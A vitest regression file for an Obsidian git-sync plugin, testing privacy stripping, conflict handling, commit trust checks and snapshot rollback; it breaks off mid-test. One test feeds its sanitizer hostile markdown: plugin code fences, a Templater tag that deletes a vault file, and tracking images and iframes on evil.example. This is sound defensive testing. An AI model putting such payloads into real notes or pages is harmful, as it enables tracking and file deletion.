import { describe, expect, it } from 'vitest';
import type { RequestUrlParam, RequestUrlResponse } from 'obsidian';
import type {
	FolderMapping,
	MappingTarget,
	ProviderAccount,
	PullRequestResult,
} from '../src/types';
import { buildVaultChangelogMarkdown, generateVaultChangelogNote } from '../src/changelog/changelog-generator';
import { decryptWithPassphrase, encryptWithPassphrase } from '../src/crypto/e2ee';
import { translate } from '../src/i18n';
import { de } from '../src/i18n/de';
import {
	buildIssueRepoFolder,
	formatIssueNoteMarkdown,
	mergeIssueNotePreservingUserContent,
	parseIssueFrontmatter,
	syncRepositoryIssues,
} from '../src/issues/issue-sync';
import GitWeavePlugin from '../src/main';
import { computeLineDiff } from '../src/merge/diff';
import { mergeThreeWay } from '../src/merge/three-way';
import {
	evaluatePrivacyGate,
	parseFrontmatter,
	stripLeadingFrontmatter,
	stripPrivateBlocks,
} from '../src/privacy/frontmatter-gate';
import { scanForSecrets } from '../src/privacy/secret-scanner';
import { ForgejoProvider } from '../src/providers/forgejo';
import { GitHubProvider } from '../src/providers/github';
import { GitLabProvider } from '../src/providers/gitlab';
import { ForgeHttpError } from '../src/providers/http';
import type {
	AtomicCommitRequest,
	AtomicCommitResult,
	BranchCommitDetail,
	CommitComparisonResult,
	CommitFileChange,
	CommitPointer,
	ConnectionTestResult,
	CreateIssueParams,
	CreateRepositoryParams,
	EnsurePullRequestParams,
	FileCommitEntry,
	GitForgeProvider,
	NoteShareResult,
	RemoteBranchTree,
	RemoteIssue,
	RemoteRepository,
	RemoteTreeEntry,
	UpsertNoteShareParams,
} from '../src/providers/provider';
import { GitWeaveSyncEngine } from '../src/sync/engine';
import { planSync } from '../src/sync/reconciler';
import {
	appendIgnoreRule,
	BACKUP_ROOT_DIR,
	createPreApplySnapshot,
	recordSnapshotWrittenFile,
	restoreSnapshot,
	type VaultFileEntry,
	type VaultStorageAdapter,
} from '../src/sync/snapshots';
import { transformMarkdownInbound, transformMarkdownOutbound } from '../src/transforms/markdown-pipeline';
import { bytesToUtf8, decodeFallbackSecretScanText, gitBlobSha1Hex, utf8ToBytes } from '../src/util/encoding';
import { escapeInlineMarkdownText, sanitizeUntrustedRemoteMarkdown } from '../src/util/markdown-sanitize';
import { isSafeRelativePath, matchesGlob, normalizePosixPath, stripPrefix } from '../src/util/paths';
import {
	createDefaultPersistedData,
	DEFAULT_ENCRYPTION,
	DEFAULT_PRIVACY_GATE,
	healPersistedData,
	healSettings,
} from '../src/util/settings-healer';

function jsonResponse(status: number, data: unknown, headers: Record<string, string> = {}): RequestUrlResponse {
	const text = JSON.stringify(data);
	const buf = Buffer.from(text, 'utf8');
	const ab = new Uint8Array(buf.byteLength);
	ab.set(buf);
	return { status, headers, text, json: data, arrayBuffer: ab.buffer };
}

function parseJsonBody(body: string | ArrayBuffer | undefined): Record<string, unknown> {
	return JSON.parse(typeof body === 'string' ? body : '{}') as Record<string, unknown>;
}

const noSleep = () => Promise.resolve();

class MemoryVault implements VaultStorageAdapter {
	readonly files = new Map<string, Uint8Array>();
	readonly folders = new Set<string>(['']);
	readonly trashed: string[] = [];
	writeCount = 0;

	folderExists(folderPath: string): boolean {
		const clean = normalizePosixPath(folderPath);
		return clean === '' || this.folders.has(clean);
	}

	fileExists(filePath: string): boolean {
		return this.files.has(normalizePosixPath(filePath));
	}

	listFilesUnder(folderPath: string): VaultFileEntry[] {
		const clean = normalizePosixPath(folderPath);
		const out: VaultFileEntry[] = [];
		for (const [path, bytes] of this.files.entries()) {
			const rel = stripPrefix(path, clean);
			if (rel !== null && rel.length > 0) {
				out.push({ path, size: bytes.byteLength, mtime: Date.now() });
			}
		}
		return out;
	}

	readBinary(filePath: string): Promise<Uint8Array> {
		const clean = normalizePosixPath(filePath);
		const bytes = this.files.get(clean);
		if (!bytes) return Promise.reject(new Error(`Missing ${clean}`));
		return Promise.resolve(new Uint8Array(bytes));
	}

	writeBinary(filePath: string, data: Uint8Array): Promise<void> {
		const clean = normalizePosixPath(filePath);
		const parts = clean.split('/');
		let dir = '';
		for (let i = 0; i < parts.length - 1; i += 1) {
			const seg = parts[i] ?? '';
			dir = dir ? `${dir}/${seg}` : seg;
			this.folders.add(dir);
		}
		this.files.set(clean, new Uint8Array(data));
		this.writeCount += 1;
		return Promise.resolve();
	}

	ensureFolder(folderPath: string): Promise<void> {
		const clean = normalizePosixPath(folderPath);
		if (clean) {
			let dir = '';
			for (const seg of clean.split('/')) {
				dir = dir ? `${dir}/${seg}` : seg;
				this.folders.add(dir);
			}
		}
		return Promise.resolve();
	}

	renameFile(oldPath: string, newPath: string): Promise<void> {
		const cleanOld = normalizePosixPath(oldPath);
		const cleanNew = normalizePosixPath(newPath);
		const data = this.files.get(cleanOld);
		if (!data) return Promise.reject(new Error(`Missing ${cleanOld}`));
		this.files.delete(cleanOld);
		this.files.set(cleanNew, data);
		return Promise.resolve();
	}

	trashFile(filePath: string): Promise<void> {
		const clean = normalizePosixPath(filePath);
		this.files.delete(clean);
		this.trashed.push(clean);
		return Promise.resolve();
	}
}

class MockProvider implements GitForgeProvider {
	readonly kind = 'github' as const;
	isPrivate = true;
	readonly branches = new Map<
		string,
		{ commitSha: string; files: Map<string, { sha: string; bytes: Uint8Array; mode?: string }> }
	>();
	readonly blobs = new Map<string, Uint8Array>();
	readonly commitCalls: AtomicCommitRequest[] = [];
	recentCommits: BranchCommitDetail[] = [];
	compareResult?: CommitComparisonResult;
	issues = new Map<number, RemoteIssue>();
	failOnPullRequest = false;
	prCallCount = 0;
	onCommitHook?: () => Promise<void>;
	private counter = 0;

	constructor() {
		this.branches.set('main', { commitSha: 'base-0', files: new Map() });
	}

	async seedRemoteFile(
		branch: string,
		path: string,
		content: string,
		commitSha = 'remote-1',
		mode?: string,
	): Promise<string> {
		const bytes = utf8ToBytes(content);
		const sha = await gitBlobSha1Hex(bytes);
		this.blobs.set(sha, bytes);
		const existing = this.branches.get(branch) ?? { commitSha, files: new Map() };
		existing.commitSha = commitSha;
		existing.files.set(path, { sha, bytes, ...(mode ? { mode } : {}) });
		this.branches.set(branch, existing);
		return sha;
	}

	testConnection(): Promise<ConnectionTestResult> {
		return Promise.resolve({ ok: true, username: 'posido', rateLimitRemaining: 5000, message: 'ok' });
	}

	listRepositories(): Promise<RemoteRepository[]> {
		return Promise.resolve([]);
	}

	getRepositoryInfo(owner: string, repo: string): Promise<RemoteRepository> {
		return Promise.resolve({
			owner,
			name: repo,
			fullName: `${owner}/${repo}`,
			defaultBranch: 'main',
			isPrivate: this.isPrivate,
		});
	}

	createRepository(params: CreateRepositoryParams): Promise<RemoteRepository> {
		return Promise.resolve({
			owner: params.owner || 'posido',
			name: params.name,
			fullName: `${params.owner || 'posido'}/${params.name}`,
			defaultBranch: 'main',
			isPrivate: params.isPrivate ?? true,
		});
	}

	listBranches(): Promise<string[]> {
		return Promise.resolve(Array.from(this.branches.keys()));
	}

	getBranchHeadTree(_o: string, _r: string, branch: string): Promise<RemoteBranchTree> {
		const b = this.branches.get(branch);
		if (!b) {
			return Promise.resolve({ branch, commitSha: null, treeSha: null, entries: [], isEmptyRepo: true });
		}
		return Promise.resolve({
			branch,
			commitSha: b.commitSha,
			treeSha: b.commitSha,
			entries: Array.from(b.files.entries()).map(([path, info]) => ({
				path,
				sha: info.sha,
				size: info.bytes.byteLength,
				type: 'blob' as const,
				...(info.mode ? { mode: info.mode } : {}),
			})),
			isEmptyRepo: false,
		});
	}

	readBlob(_o: string, _r: string, blobSha: string): Promise<Uint8Array> {
		const found = this.blobs.get(blobSha);
		if (!found) return Promise.reject(new ForgeHttpError(404, '/git/blobs', `Missing blob ${blobSha}`));
		return Promise.resolve(new Uint8Array(found));
	}

	async commitAtomicBatch(params: AtomicCommitRequest): Promise<AtomicCommitResult> {
		this.commitCalls.push(params);
		const baseBranch = this.branches.get(params.baseBranch);
		const existingTarget = this.branches.get(params.targetBranch);
		const nextFiles = new Map(existingTarget?.files ?? baseBranch?.files ?? []);
		for (const change of params.changes) {
			if (change.operation === 'delete') {
				nextFiles.delete(change.path);
				continue;
			}
			if (change.operation === 'rename' && change.previousPath) {
				nextFiles.delete(change.previousPath);
			}
			const bytes = change.content ?? new Uint8Array();
			const sha = await gitBlobSha1Hex(bytes);
			this.blobs.set(sha, new Uint8Array(bytes));
			nextFiles.set(change.path, {
				sha,
				bytes: new Uint8Array(bytes),
				...(change.mode ? { mode: change.mode } : {}),
			});
		}
		this.counter += 1;
		const commitSha = `own-commit-${this.counter}`;
		this.branches.set(params.targetBranch, { commitSha, files: nextFiles });
		if (this.onCommitHook) {
			await this.onCommitHook();
		}
		return { commitSha, branch: params.targetBranch, branchCreated: !existingTarget };
	}

	ensurePullRequest(params: EnsurePullRequestParams): Promise<PullRequestResult> {
		this.prCallCount += 1;
		if (this.failOnPullRequest) {
			return Promise.reject(new Error('Simulated PR failure'));
		}
		return Promise.resolve({
			number: 1,
			url: `https://github.com/${params.owner}/${params.repo}/pull/1`,
			title: params.title,
			branch: params.headBranch,
			created: true,
		});
	}

	listFileHistory(): Promise<FileCommitEntry[]> {
		return Promise.resolve([]);
	}

	listCommitPage(): Promise<CommitPointer[]> {
		return Promise.resolve([]);
	}

	getCommitTree(): Promise<RemoteTreeEntry[]> {
		return Promise.resolve([]);
	}

	getCommitChanges(): Promise<CommitFileChange[]> {
		return Promise.resolve([]);
	}

	listRecentBranchCommits(): Promise<BranchCommitDetail[]> {
		return Promise.resolve(this.recentCommits);
	}

	compareCommits(_o: string, _r: string, baseSha: string, headSha: string): Promise<CommitComparisonResult> {
		if (this.compareResult) {
			return Promise.resolve(this.compareResult);
		}
		if (baseSha === headSha) {
			return Promise.resolve({ status: 'identical', commits: [], truncated: false });
		}
		return Promise.resolve({ status: 'ahead', commits: [...this.recentCommits], truncated: false });
	}

	readFileAtCommit(): Promise<Uint8Array> {
		return Promise.resolve(new Uint8Array());
	}

	upsertNoteShare(params: UpsertNoteShareParams): Promise<NoteShareResult> {
		return Promise.resolve({
			id: params.existingId ?? 'share-1',
			url: 'https://gist.github.com/share-1',
			updated: Boolean(params.existingId),
		});
	}

	listIssues(_o: string, _r: string, state: 'open' | 'closed' | 'all' = 'open'): Promise<RemoteIssue[]> {
		return Promise.resolve(
			Array.from(this.issues.values()).filter((i) => state === 'all' || i.state === state),
		);
	}

	getIssue(_o: string, _r: string, issueNumber: number): Promise<RemoteIssue | null> {
		return Promise.resolve(this.issues.get(issueNumber) ?? null);
	}

	createIssue(_o: string, _r: string, params: CreateIssueParams): Promise<RemoteIssue> {
		return Promise.resolve({
			number: 1,
			title: params.title,
			body: params.body,
			state: 'open',
			labels: params.labels ?? [],
			url: 'https://github.com/posido/vault/issues/1',
			author: 'posido',
			updatedAt: '2026-12-24T10:00:00Z',
		});
	}

	updateIssueState(_o: string, _r: string, issueNumber: number, state: 'open' | 'closed'): Promise<RemoteIssue> {
		const existing = this.issues.get(issueNumber);
		return Promise.resolve({
			number: issueNumber,
			title: existing?.title ?? `Issue ${issueNumber}`,
			body: existing?.body ?? '',
			state,
			labels: existing?.labels ?? [],
			url: `https://github.com/posido/vault/issues/${issueNumber}`,
			author: 'posido',
			updatedAt: '2026-12-24T10:00:00Z',
		});
	}
}

function makeMapping(overrides: Partial<FolderMapping> = {}, targetOverrides: Partial<MappingTarget> = {}) {
	const target: MappingTarget = {
		id: 'tgt-1',
		accountId: 'acct-1',
		owner: 'posido',
		repo: 'vault',
		branch: 'main',
		remotePath: '',
		branchMode: 'direct',
		draftBranchPrefix: 'gitweave/sync',
		prTitleTemplate: 'Vault sync: {{mapping}}',
		...targetOverrides,
	};
	const mapping: FolderMapping = {
		id: 'map-1',
		label: 'Notes',
		enabled: true,
		localFolder: 'Notes',
		targets: [target],
		direction: 'bidirectional',
		schedule: 'manual',
		intervalMinutes: 15,
		transformProfile: 'none',
		assetRemoteDir: 'assets',
		requirePrivateRepo: true,
		requireSignedCommits: false,
		trustedCommitAuthors: [],
		privacyGate: { ...DEFAULT_PRIVACY_GATE },
		encryption: { ...DEFAULT_ENCRYPTION, secretKeyId: 'gitweave-e2ee-map-1' },
		...overrides,
	};
	return { mapping, target };
}

describe('v0.1.1 re-review hardening regressions (RECHECK-1..25)', () => {
	it('RECHECK-1: pull-only conflict with use-local never pushes to a public repo and stays unchanged on next sync', async () => {
		const vault = new MemoryVault();
		const localNote = '# Public\n\n%%private\nTOP_SECRET_LOCAL\n%%\n\nBody text\n';
		await vault.writeBinary('Notes/doc.md', utf8ToBytes(localNote));

		const provider = new MockProvider();
		provider.isPrivate = false;
		await provider.seedRemoteFile('main', 'doc.md', '# Public\n\nRemote edit\n', 'remote-1');

		let persisted = createDefaultPersistedData();
		const engine = new GitWeaveSyncEngine({
			vault,
			getProvider: () => Promise.resolve(provider),
			getE2eePassphrase: () => Promise.resolve(null),
			getPersistedData: () => persisted,
			savePersistedData: (next) => {
				persisted = next;
				return Promise.resolve();
			},
		});

		const { mapping, target } = makeMapping({ direction: 'pull-only', requirePrivateRepo: true });
		const first = await engine.executeSync(mapping, target);
		expect(first.status).toBe('needs-conflict-resolution');
		expect(provider.commitCalls).toHaveLength(0);

		const resolved = await engine.executeSync(mapping, target, {
			resolvedConflicts: { 'doc.md': { kind: 'use-local' } },
		});
		expect(resolved.status).toBe('noop');
		expect(resolved.appliedPushes).toBe(0);
		expect(provider.commitCalls).toHaveLength(0);
		expect(bytesToUtf8(await vault.readBinary('Notes/doc.md'))).toContain('TOP_SECRET_LOCAL');

		// Next sync must NOT re-prompt when remote did not change.
		const nextPlan = await engine.computeDryRun(mapping, target);
		expect(nextPlan.plan.operations.find((op) => op.path === 'doc.md')?.kind).toBe('unchanged');
	});

	it('RECHECK-2 & RECHECK-14: handles list/blockquote fences, unclosed fences shielding private blocks, escaped backticks, and quoted YAML keys', () => {
		const listFenceDoc = [
			'- ```js',
			'  const x = 1;',
			'  ```',
			'%%private',
			'LEAK_AFTER_LIST_FENCE',
			'%%',
			'Visible end',
		].join('\n');
		const listRes = stripPrivateBlocks(listFenceDoc);
		expect(listRes.unclosed).toBe(false);
		expect(listRes.count).toBe(1);
		expect(listRes.text).not.toContain('LEAK_AFTER_LIST_FENCE');
		expect(listRes.text).toContain('Visible end');

		const quoteFenceDoc = [
			'> ```js',
			'> console.log(1);',
			'> ```',
			'%%private QUOTE_SECRET %%',
		].join('\n');
		const quoteRes = stripPrivateBlocks(quoteFenceDoc);
		expect(quoteRes.count).toBe(1);
		expect(quoteRes.text).not.toContain('QUOTE_SECRET');

		const unclosedFenceWithPrivate = ['```js', '%%private HIDDEN_IN_UNCLOSED_FENCE %%'].join('\n');
		const unclosedGate = evaluatePrivacyGate('note.md', unclosedFenceWithPrivate, DEFAULT_PRIVACY_GATE);
		expect(unclosedGate.allowed).toBe(false);
		expect(unclosedGate.reason).toMatch(/unclosed/i);

		const escapedTickDoc = 'Literal \\` tick before %%private ESCAPED_SECRET %% end';
		const escapedRes = stripPrivateBlocks(escapedTickDoc);
		expect(escapedRes.count).toBe(1);
		expect(escapedRes.text).not.toContain('ESCAPED_SECRET');

		const quotedYaml = '---\n"private": true\n---\n# Secret note\n';
		const quotedGate = evaluatePrivacyGate('secret.md', quotedYaml, DEFAULT_PRIVACY_GATE);
		expect(quotedGate.allowed).toBe(false);
	});

	it('RECHECK-3, RECHECK-11 & RECHECK-19: neutralizes list/quote plugin fences, templater tags everywhere, multi-backtick $=, managed end markers, and HTML/reference media', () => {
		const hostile = [
			'- ```dataviewjs',
			'  alert(1)',
			'  ```',
			'> ```js-engine',
			'> alert(2)',
			'> ```',
			'```button',
			'name Run',
			'```',
			'```md',
			'<%* app.vault.adapter.remove("x") %>',
			'```',
			'Inline `` $= dv.current() `` and <!-- gitweave:issue-end -->',
			'![ref][tracker]',
			'[tracker]: https://evil.example/px.png',
			'![ang](<https://evil.example/a.png>)',
			'![proto](//evil.example/p.png)',
			'<img\nsrc="https://evil.example/ml.png">',
			'<iframe src="https://evil.example/frame"></iframe>',
			'<video src="https://evil.example/v.mp4"></video>',
		].join('\n');

		const clean = sanitizeUntrustedRemoteMarkdown(hostile);
		expect(clean).not.toContain('dataviewjs');
		expect(clean).not.toContain('js-engine');
		expect(clean).not.toContain('```button');
		expect(clean).not.toContain('<%');
		expect(clean).not.toContain('%>');
		expect(clean).toContain('`` \\$= dv.current() ``');
		expect(clean).not.toContain('<!-- gitweave:issue-end -->');
		expect(clean).not.toContain('![ref][tracker]');
		expect(clean).not.toContain('![ang](');
		expect(clean).not.toContain('![proto](');
		expect(clean).not.toMatch(/<img[\s>]/i);
		expect(clean).not.toMatch(/<iframe/i);
		expect(clean).not.toMatch(/<video/i);

		const titleEscaped = escapeInlineMarkdownText('Bad <%* title %> <!-- gitweave:issue-end -->');
		expect(titleEscaped).not.toContain('<%');
		expect(titleEscaped).not.toContain('%>');
		expect(titleEscaped).not.toContain('<!-- gitweave:');
	});

	it('RECHECK-4, RECHECK-5 & RECHECK-12: uses compareCommits for full range, rejects diverged/truncated history, requires verified signatures and trusted committer', async () => {
		const vault = new MemoryVault();
		const provider = new MockProvider();
		await provider.seedRemoteFile('main', 'a.md', '# New', 'head-2');

		let persisted = createDefaultPersistedData();
		persisted = {
			...persisted,
			targetStates: {
				'tgt-1': {
					targetId: 'tgt-1',
					lastCommitSha: 'head-0',
					lastSyncedAt: '2026-12-24T00:00:00Z',
					lastError: null,
					files: {},
				},
			},
		};

		const engine = new GitWeaveSyncEngine({
			vault,
			getProvider: () => Promise.resolve(provider),
			getE2eePassphrase: () => Promise.resolve(null),
			getPersistedData: () => persisted,
			savePersistedData: (next) => {
				persisted = next;
				return Promise.resolve();
			},
		});

		const { mapping, target } = makeMapping({ trustedCommitAuthors: ['posido'] });

		// Diverged history must abort
		provider.compareResult = { status: 'diverged', commits: [], truncated: false };
		expect((await engine.computeDryRun(mapping, target)).plan.aborted?.code).toBe('UNTRUSTED_COMMIT_AUTHOR');

		// Truncated comparison must abort
		provider.compareResult = {
			status: 'ahead',
			truncated: true,
			commits: [
				{
					sha: 'head-2',
					shortSha: 'head-2',
					message: 'Merge PR',
					authorName: 'Posido',
					authorUsername: 'posido',
					committerUsername: 'web-flow',
					dateIso: '2026-12-24T10:00:00Z',
					url: 'https://github.com/posido/vault/commit/head-2',
					verified: true,
				},
			],
		};
		expect((await engine.computeDryRun(mapping, target)).plan.aborted?.code).toBe('UNTRUSTED_COMMIT_AUTHOR');

		// Spoofed author (verified commit signed by untrusted committer mallory) must abort
		provider.compareResult = {
			status: 'ahead',
			truncated: false,
			commits: [
				{
					sha: 'head-2',
					shortSha: 'head-2',
					message: 'Spoofed email author',
					authorName: 'Posido',
					authorUsername: 'posido',
					committerUsername: 'mallory',
					dateIso: '2026-12-24T10:00:00Z',
					url: 'https://github.com/posido/vault/commit/head-2',
					verified: true,
				},
			],
		};
		expect((await engine.computeDryRun(mapping, target)).plan.aborted?.code).toBe('UNTRUSTED_COMMIT_AUTHOR');

		// Verified commit by posido with web-flow committer (GitHub merge) succeeds
		provider.compareResult = {
			status: 'ahead',
			truncated: false,
			commits: [
				{
					sha: 'head-2',
					shortSha: 'head-2',
					message: 'Legit merge',
					authorName: 'Posido',
					authorUsername: 'posido',
					committerUsername: 'web-flow',
					dateIso: '2026-12-24T10:00:00Z',
					url: 'https://github.com/posido/vault/commit/head-2',
					verified: true,
				},
			],
		};
		expect((await engine.computeDryRun(mapping, target)).plan.aborted).toBeNull();
	});

	it('RECHECK-6: Forgejo commitAtomicBatch aborts when branch head moved since planning or commit parent mismatches', async () => {
		const fjMoved = new ForgejoProvider({
			apiBaseUrl: 'https://codeberg.org/api/v1',
			token: 'tok',
			sleep: noSleep,
			transport: async (param: RequestUrlParam) => {
				if (param.method === 'GET' && param.url.includes('/branches/main')) {
					return jsonResponse(200, { name: 'main', commit: { id: 'foreign-head-999' } });
				}
				return jsonResponse(404, {});
			},
		});

		await expect(
			fjMoved.commitAtomicBatch({
				owner: 'posido',
				repo: 'vault',
				baseBranch: 'main',
				targetBranch: 'main',
				createBranchIfMissing: false,
				baseCommitSha: 'planned-base-111',
				baseTreeSha: 'planned-base-111',
				message: 'Sync',
				changes: [{ operation: 'update', path: 'a.md', content: utf8ToBytes('hi'), existingSha: 's1' }],
			}),
		).rejects.toThrow(/changed remotely/i);

		const fjRacedParent = new ForgejoProvider({
			apiBaseUrl: 'https://codeberg.org/api/v1',
			token: 'tok',
			sleep: noSleep,
			transport: async (param: RequestUrlParam) => {
				if (param.method === 'GET' && param.url.includes('/branches/main')) {
					return jsonResponse(200, { name: 'main', commit: { id: 'planned-base-111' } });
				}
				if (param.method === 'POST' && param.url.endsWith('/contents')) {
					return jsonResponse(201, {
						commit: { sha: 'new-commit-222', parents: [{ sha: 'raced-foreign-777' }] },
					});
				}
				return jsonResponse(404, {});
			},
		});

		await expect(
			fjRacedParent.commitAtomicBatch({
				owner: 'posido',
				repo: 'vault',
				baseBranch: 'main',
				targetBranch: 'main',
				createBranchIfMissing: false,
				baseCommitSha: 'planned-base-111',
				baseTreeSha: 'planned-base-111',
				message: 'Sync',
				changes: [{ operation: 'update', path: 'a.md', content: utf8ToBytes('hi'), existingSha: 's1' }],
			}),
		).rejects.toThrow(/parent does not match/i);
	});

	it('RECHECK-7 & RECHECK-13: rollback preserves unrecorded edits and isolates root manifest.json backup under files/', async () => {
		const vault = new MemoryVault();
		await vault.writeBinary('manifest.json', utf8ToBytes('{"id":"vault-root-manifest"}'));
		await vault.writeBinary('untouched.md', utf8ToBytes('before-sync'));

		const snapDir = await createPreApplySnapshot(
			vault,
			'run-r7',
			'',
			['manifest.json', 'untouched.md', 'planned-new.md'],
			'2026-12-24T10:00:00Z',
		);

		expect(vault.fileExists(`${snapDir}/manifest.json`)).toBe(true);
		expect(vault.fileExists(`${snapDir}/files/manifest.json`)).toBe(true);
		expect(snapDir.startsWith(BACKUP_ROOT_DIR)).toBe(true);

		// Simulate sync modifying manifest.json (recorded), while user edits untouched.md and creates planned-new.md (unrecorded!)
		const syncWritten = utf8ToBytes('{"id":"modified-by-sync"}');
		await vault.writeBinary('manifest.json', syncWritten);
		await recordSnapshotWrittenFile(vault, snapDir, 'manifest.json', await gitBlobSha1Hex(syncWritten));
		await vault.writeBinary('untouched.md', utf8ToBytes('user-edited-during-sync'));
		await vault.writeBinary('planned-new.md', utf8ToBytes('user-created-file'));

		await restoreSnapshot(vault, snapDir, '');

		// Recorded manifest.json restores cleanly from files/manifest.json
		expect(bytesToUtf8(await vault.readBinary('manifest.json'))).toBe('{"id":"vault-root-manifest"}');
		// Unrecorded user edit on untouched.md is preserved and backup written to .recovered
		expect(bytesToUtf8(await vault.readBinary('untouched.md'))).toBe('user-edited-during-sync');
		expect(bytesToUtf8(await vault.readBinary('untouched.recovered.md'))).toBe('before-sync');
		// Unrecorded user file at planned-new.md is NOT trashed
		expect(vault.fileExists('planned-new.md')).toBe(true);
		expect(bytesToUtf8(await vault.readBinary('planned-new.md'))).toBe('user-created-file');
	});

	it('RECHECK-8: skipped mid-sync merge does not advance baseline to pushedRemoteShas', async () => {
		const vault = new MemoryVault();
		const baseText = 'Line 1\nLine 2\nLine 3\n';
		const localText = 'Line 1 local\nLine 2\nLine 3\n';
		const remoteText = 'Line 1\nLine 2\nLine 3 remote\n';
		await vault.writeBinary('Notes/doc.md', utf8ToBytes(localText));

		const provider = new MockProvider();
		const baseBytes = utf8ToBytes(baseText);
		const baseSha = await gitBlobSha1Hex(baseBytes);
		provider.blobs.set(baseSha, baseBytes);
		await provider.seedRemoteFile('main', 'doc.md', remoteText, 'remote-2');

		// User edits the file while commitAtomicBatch is in flight
		provider.onCommitHook = async () => {
			await vault.writeBinary('Notes/doc.md', utf8ToBytes('Line 1 local+midsync\nLine 2\nLine 3\n'));
		};

		let persisted = createDefaultPersistedData();
		persisted = {
			...persisted,
			targetStates: {
				'tgt-1': {
					targetId: 'tgt-1',
					lastCommitSha: 'base-0',
					lastSyncedAt: '2026-12-24T00:00:00Z',
					lastError: null,
					files: {
						'doc.md': {
							path: 'doc.md',
							localBlobSha: baseSha,
							remoteBlobSha: baseSha,
							baseBlobSha: baseSha,
							lastSyncedAt: '2026-12-24T00:00:00Z',
							encrypted: false,
						},
					},
				},
			},
		};

		const engine = new GitWeaveSyncEngine({
			vault,
			getProvider: () => Promise.resolve(provider),
			getE2eePassphrase: () => Promise.resolve(null),
			getPersistedData: () => persisted,
			savePersistedData: (next) => {
				persisted = next;
				return Promise.resolve();
			},
		});

		const { mapping, target } = makeMapping();
		const res = await engine.executeSync(mapping, target);
		expect(res.conflicts).toContain('doc.md');
		// Baseline MUST remain baseSha so next sync performs a 3-way merge instead of pushing over remote!
		expect(persisted.targetStates['tgt-1']?.files['doc.md']?.baseBlobSha).toBe(baseSha);
		const nextPlan = await engine.computeDryRun(mapping, target);
		expect(nextPlan.plan.operations.find((op) => op.path === 'doc.md')?.kind).toBe('three-way-merge');
	});

	it('RECHECK-9 & RECHECK-22: preserves ownCommitShas/draftBranches across noop & post-commit failure, and skips redundant PR-mode local snapshots', async () => {
		const vault = new MemoryVault();
		const baseText = 'A\nB\nC\n';
		const localText = 'A-local\nB\nC\n';
		const remoteText = 'A\nB\nC-remote\n';
		await vault.writeBinary('Notes/doc.md', utf8ToBytes(localText));

		const provider = new MockProvider();
		const baseBytes = utf8ToBytes(baseText);
		const baseSha = await gitBlobSha1Hex(baseBytes);
		provider.blobs.set(baseSha, baseBytes);
		await provider.seedRemoteFile('main', 'doc.md', remoteText, 'remote-1');

		let persisted = createDefaultPersistedData();
		persisted = {
			...persisted,
			targetStates: {
				'tgt-1': {
					targetId: 'tgt-1',
					lastCommitSha: 'base-0',
					lastSyncedAt: '2026-12-24T00:00:00Z',
					lastError: null,
					ownCommitShas: ['prev-own-sha'],
					draftBranches: { 'gitweave/sync-notes': {} },
					files: {
						'doc.md': {
							path: 'doc.md',
							localBlobSha: baseSha,
							remoteBlobSha: baseSha,
							baseBlobSha: baseSha,
							lastSyncedAt: '2026-12-24T00:00:00Z',
							encrypted: false,
						},
					},
				},
			},
		};

		const engine = new GitWeaveSyncEngine({
			vault,
			getProvider: () => Promise.resolve(provider),
			getE2eePassphrase: () => Promise.resolve(null),
			getPersistedData: () => persisted,
			savePersistedData: (next) => {
				persisted = next;
				return Promise.resolve();
			},
		});

		const { mapping, target } = makeMapping({}, { branchMode: 'pull-request' });

		// First sync in PR mode merges locally and pushes to draft branch
		const first = await engine.executeSync(mapping, target);
		expect(first.status).toBe('synced');
		expect(first.appliedPushes).toBe(1);
		expect(persisted.targetStates['tgt-1']?.ownCommitShas).toContain('prev-own-sha');
		expect(persisted.targetStates['tgt-1']?.ownCommitShas).toContain('own-commit-1');

		// Second sync before PR merges must be a clean noop with ZERO writes and NO snapshot!
		const writesBefore = vault.writeCount;
		const second = await engine.executeSync(mapping, target);
		expect(second.status).toBe('noop');
		expect(second.snapshotDir).toBeNull();
		expect(vault.writeCount).toBe(writesBefore);

		// Post-commit failure (opening_pr fails) must STILL retain the committed SHA in ownCommitShas!
		await vault.writeBinary('Notes/extra.md', utf8ToBytes('# Extra'));
		provider.failOnPullRequest = true;
		const failedPr = await engine.executeSync(mapping, target);
		expect(failedPr.status).toBe('error');
		expect(persisted.targetStates['tgt-1']?.ownCommitShas).toContain('own-commit-2');
	});

	it('RECHECK-10 & RECHECK-25: GitLab snippet update omits visibility and listRecentBranchCommits skips signature fetches when verifySignatures=false', async () => {
		let putBody: Record<string, unknown> = {};
		let sigRequests = 0;
		const gl = new GitLabProvider({
			apiBaseUrl: 'https://gitlab.com/api/v4',
			token: 'tok',
			sleep: noSleep,
			transport: async (param: RequestUrlParam) => {
				if (param.method === 'PUT' && param.url.endsWith('/snippets/77')) {
					putBody = parseJsonBody(param.body);
					return jsonResponse(200, { id: 77, web_url: 'https://gitlab.com/-/snippets/77' });
				}
				if (param.method === 'GET' && param.url.includes('/repository/commits?')) {
					return jsonResponse(200, [
						{ id: 'c1', short_id: 'c1', title: 'One', author_name: 'posido' },
						{ id: 'c2', short_id: 'c2', title: 'Two', author_name: 'posido' },
					]);
				}
				if (param.url.endsWith('/signature')) {
					sigRequests += 1;
					return jsonResponse(200, { verification_status: 'verified' });
				}
				return jsonResponse(404, {});
			},
		});

		await gl.upsertNoteShare({
			existingId: '77',
			filename: 'note.md',
			content: '# Updated',
			description: 'Desc',
			isPublic: true,
		});
		expect('visibility' in putBody).toBe(false);

		await gl.listRecentBranchCommits('posido', 'vault', 'main', {
			includeFiles: false,
			verifySignatures: false,
		});
		expect(sigRequests).toBe(0);
	});

	it('RECHECK-15 & RECHECK-17: keeps foo.bar and foo-bar issue folders distinct, avoids overwriting existing files, and reports PR-heavy GitHub truncation', async () => {
		expect(buildIssueRepoFolder('Notes', 'org', 'foo.bar')).not.toBe(
			buildIssueRepoFolder('Notes', 'org', 'foo-bar'),
		);

		const vault = new MemoryVault();
		const provider = new MockProvider();
		provider.issues.set(1, {
			number: 1,
			title: 'Bug',
			body: 'Details',
			state: 'open',
			labels: [],
			url: 'https://github.com/posido/vault/issues/1',
			author: 'posido',
			updatedAt: '2026-12-24T10:00:00Z',
		});

		const { mapping, target } = makeMapping();
		const repoFolder = buildIssueRepoFolder(mapping.localFolder, target.owner, target.repo);
		const preExistingPath = `${repoFolder}/issue-1-bug.md`;
		await vault.writeBinary(preExistingPath, utf8ToBytes('# User unrelated note'));

		const syncRes = await syncRepositoryIssues({ vault, provider, mapping, target });
		expect(syncRes.imported).toBe(1);
		// Original unrelated file is preserved; new issue uses -2 suffix
		expect(bytesToUtf8(await vault.readBinary(preExistingPath))).toBe('# User unrelated note');
		expect(vault.fileExists(`${repoFolder}/issue-1-bug-2.md`)).toBe(true);

